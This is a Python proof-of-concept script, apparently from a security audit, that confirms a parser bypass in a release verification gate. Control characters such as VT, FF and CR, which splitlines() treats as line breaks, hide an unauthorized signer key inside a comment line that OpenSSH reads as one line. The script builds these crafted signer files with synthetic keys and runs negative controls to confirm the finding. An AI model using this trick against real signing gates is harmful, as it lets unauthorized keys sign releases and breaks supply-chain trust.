#!/usr/bin/env python3
"""PoC (slice R, draft.23): parse_ssh_allowed_signers splits with Python str.splitlines() BEFORE its control-character
check, so VT/FF/FS/GS/RS/CR (0x0b 0x0c 0x1c 0x1d 0x1e 0x0d) act as invisible line breaks for the gate only.
OpenSSH (sshsig.c reads lines up to LF) sees ONE line - a '#' comment - while the gate authorizes a hidden
principal -> key entry, although CONFORMANCE.md §4.1 forbids control characters in the signer files.

Anchors: tools/verify_rc1_gate.py:513-531 (docstring "forbidding ... non-ASCII/control characters"; `for lineno,
raw_line in enumerate(text.splitlines(), 1)` then the per-line control check), CONFORMANCE.md:68 ("no control/non-ASCII
chars"), :105 ("strictly forbidding ... quotes/control/non-ASCII whitespace").

Run from the repo root with the venv python. Synthetic keys only. Final line `RESULT: CONFIRMED|NOT-CONFIRMED ...`;
exit 0 confirmed, 1 not confirmed, 2 error.
"""
from __future__ import annotations

import os
import subprocess
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import rc1lib23 as L  # noqa: E402

WORK = Path(os.environ.get("POC_WORK", "/tmp/claude-1001/s/276296953222/scratchpad/R/poc-splitlines"))
TAG = "v1.0.0-rc1"
SEPS = {"VT": "\x0b", "FF": "\x0c", "FS": "\x1c", "GS": "\x1d", "RS": "\x1e", "CR": "\r"}


def keygen_verify(signers: bytes, principal: str, sig: str, data: bytes) -> tuple[int, str]:
    with tempfile.TemporaryDirectory() as td:
        (Path(td) / "s").write_bytes(signers)
        (Path(td) / "sig").write_text(sig)
        p = subprocess.run(["ssh-keygen", "-Y", "verify", "-f", str(Path(td) / "s"), "-I", principal, "-n", L.NS,
                            "-s", str(Path(td) / "sig")], input=data, capture_output=True)
        return p.returncode, (p.stdout + p.stderr).decode(errors="replace").strip()


def main() -> int:
    clone = L.shared_clone()
    G = L.load_gate(clone / "tools" / "verify_rc1_gate.py")
    tree, _ = L.make_tree(WORK, clone, "rc1", L.AUDITED_COMMIT, L.BASE_TAG, TAG, G, extras=True, regtest=True)
    nd = L.canonical_ndjson(WORK)
    ndb = nd.read_bytes()
    nsha, ntot = L.sha(ndb), len(ndb.splitlines())
    dig = L.digests(G, tree, TAG)
    kd = WORK / "keys"
    L.gen_keys(kd, ["go", "rust", "hidden", "release"])
    rel_text = f'release-dryrun@seallink.invalid namespaces="git" {L.pub(kd, "release")}\n'
    rt = L.stage_runner(WORK, clone, "rt", rel_signers_text=rel_text)
    gp, rp = L.IMPL["go"]["principal"], L.IMPL["rust"]["principal"]
    ns = f'namespaces="{L.NS}"'
    man_hidden = L.build_manifest(kd, TAG, dig, nsha, ntot, sign_keys={"go": "go", "rust": "hidden"})
    rust_payload = L.payload(TAG, "rust", L.IMPL["rust"]["repo_commit"], L.IMPL["rust"]["toolchain"], ntot, nsha, dig)
    rust_sig = man_hidden["implementations"][1]["attestation_sig"]
    ok = True
    print("implementer-signers line 2 = '# rust signer: pending review (see PR 42)<SEP>" + rp + " " + ns + " <hidden key>'")
    for nm, sep in SEPS.items():
        text = (f"{gp} {ns} {L.pub(kd, 'go')}\n"
                f"# rust signer: pending review (see PR 42){sep}{rp} {ns} {L.pub(kd, 'hidden')}\n").encode("ascii")
        rc, out = L.gate_cli(rt, tree, TAG, nd, manifest=man_hidden, imp_signers=text)
        krc, kout = keygen_verify(text, rp, rust_sig, rust_payload)
        lines_openssh = text.count(b"\n")
        print(f"[{nm} 0x{ord(sep):02x}] gate exit={rc} :: {L.last_line(out)[:120]}")
        print(f"[{nm} 0x{ord(sep):02x}] ssh-keygen -Y verify on the SAME file, rust principal: exit={krc} :: {L.last_line(kout)[:120]}"
              f"  (LF-delimited lines: {lines_openssh}; gate lines: {len(text.decode().splitlines())})")
        ok &= rc == 0 and krc != 0
    # controls
    ctl = (f"{gp} {ns} {L.pub(kd, 'go')}\n# x\x1f{rp} {ns} {L.pub(kd, 'hidden')}\n").encode()
    rc, out = L.gate_cli(rt, tree, TAG, nd, manifest=man_hidden, imp_signers=ctl)
    print(f"[control US 0x1f, not a splitlines separator] gate exit={rc} :: {L.last_line(out)[:120]}")
    ok &= rc != 0 and "control character" in out
    vis = (f"{gp} {ns} {L.pub(kd, 'go')}\n{rp} {ns} {L.pub(kd, 'hidden')}\n").encode()
    krc, kout = keygen_verify(vis, rp, rust_sig, rust_payload)
    print(f"[control visible line] ssh-keygen exit={krc} :: {L.last_line(kout)[:100]}")
    # ALLOWED_SIGNERS: the trick can only ADD release keys for the gate (fail-closed), never hide one
    allowed_hidden = (rel_text.rstrip("\n") + f"\n# retired signers archive\x0bold-maintainer@seallink.invalid {L.pub(kd, 'go')}\n").encode()
    relp = WORK / "allowed-hidden"
    relp.write_bytes(allowed_hidden)
    man_honest = L.build_manifest(kd, TAG, dig, nsha, ntot)
    rc, out = L.gate_cli(rt, tree, TAG, nd, manifest=man_honest, imp_signers=f"{gp} {ns} {L.pub(kd, 'go')}\n{rp} {ns} {L.pub(kd, 'rust')}\n",
                         rel_signers=relp)
    print(f"[ALLOWED_SIGNERS hidden line holding the go key] gate exit={rc} :: {L.last_line(out)[:120]}  (fail-closed direction only)")
    ok &= rc != 0 and "MUST NOT reuse" in out
    crlf = (f"{gp} {ns} {L.pub(kd, 'go')}\r\n{rp} {ns} {L.pub(kd, 'rust')}\r\n").encode()
    rc, out = L.gate_cli(rt, tree, TAG, nd, manifest=man_honest, imp_signers=crlf)
    print(f"[observation: CRLF file] gate exit={rc} :: {L.last_line(out)[:100]}")
    if ok:
        print("RESULT: CONFIRMED -- for each of VT/FF/FS/GS/RS/CR the gate accepts a signer file whose '#'-comment line hides "
              "'rust principal -> key' and PASSES a rust attestation signed by that key, while ssh-keygen -Y verify on the same "
              "file finds no such principal; non-separator control 0x1f is rejected")
        return 0
    print("RESULT: NOT-CONFIRMED -- see lines above")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:  # noqa: BLE001
        import traceback
        traceback.print_exc()
        print(f"RESULT: NOT-CONFIRMED -- error: {exc}")
        sys.exit(2)
